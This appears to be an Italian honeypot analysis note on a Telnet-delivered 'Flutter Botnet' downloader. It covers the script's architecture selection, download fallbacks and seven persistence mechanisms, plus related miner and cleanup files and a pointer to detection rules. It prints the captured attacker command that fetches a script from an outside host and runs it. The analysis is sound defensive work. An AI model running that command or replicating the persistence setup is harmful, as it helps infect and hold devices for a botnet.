# 24 — Telnet: downloader "Flutter Botnet" (`dl.sh`) con persistenza multipla

Catturato il 2026-12-10 alle 06:49 UTC (Telnet, utente `root`) da `36.255.97[.]219`. Binari non nel repo.

## Comando ricevuto
`cd /tmp; wget -q http://heybich.duckdns[.]org/dl.sh -O b.sh; chmod +x b.sh; sh b.sh; rm -f b.sh`

## `dl.sh` (4962 byte, SHA-256 `bd0de49bbbe6144e75577270eb49d84b7e504fd213cf79ca067c18274248b893`)
- Intestazione: "Flutter Botnet — Downloader + Persistence". C2 in base64 nello script: `heybich.duckdns[.]org:80`.
- Sceglie il binario da `uname -m`: `flutter.{x86_64,x86,arm7,arm,arm8,mips,mipsel,ppc,sparc,sh4,m68k}` (11 architetture).
- Scarica con fallback HTTP (curl/wget/busybox) → TFTP → FTP, in `/tmp/.m_http` | `.m_tftp` | `.m_ftp`; lo esegue con l'argomento `spread` se supera 10 000 byte.
- Persistenza, 7 meccanismi: cron (`@reboot` e ogni 5 min), `/etc/rc.local`, unità systemd `bot.service`, `/etc/init.d/99bot`, copia in `/data/local/tmp/bot` (Android), watchdog `/tmp/watchdog.sh` ogni 30 s, riga in `.bashrc`/`.profile`.
- Nota: il watchdog controlla solo `.m_http`; se il download è avvenuto via TFTP/FTP riavvia un file inesistente.
- Il honeypot non ha seguito il download: il binario `flutter.*` non è stato catturato e non è stato contattato il C2.

## Altri file del 2026-12-09/10
| File | SHA-256 | Cosa è |
|---|---|---|
| `0c99433c…_.k` | `0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54` | Script di 202 byte, inviato con `echo` esadecimale da `186.179.103[.]146` (Telnet, utente `enable`): uccide ogni processo il cui `/proc/PID/exe` è "(deleted)", cioè binari cancellati dopo l'avvio. Pulizia dei concorrenti. Non attribuito a Flutter. |
| `a295cf73…_ssh_.kw95547.json` | `a295cf73ccbdd6aa7f437350cbd0b89cb37ae2c05722e035d46571445c9b95ab` | Config XMRig `kworker`: stesso pool `gulf.moneroocean[.]stream:10128` e stesso `rig-id` `n87` della cartella 23 (lì `sysd`), consegnata via `scp` da `79.112.109[.]134` (SSH, utente `support`) in `~/.cache/kworker.json`. Stesso attore probabile. Archiviato in `23_Redis_Cron_XMRig_Linux`. |
| `5c96759f…_telnet_3gOHvDP_vCs` | `5c96759f597e5f1aff8d260a2775c9fa401b86da2158d93b3beb71875e6050bb` | Pagina YouTube (marcatore `?sexybot`), non malware. Archiviata in `02_Mirai_HTTP_Stager`. |

## Rilevamento
`../yara/flutter_downloader.yar`; IOC in `ioc_feeds/`.
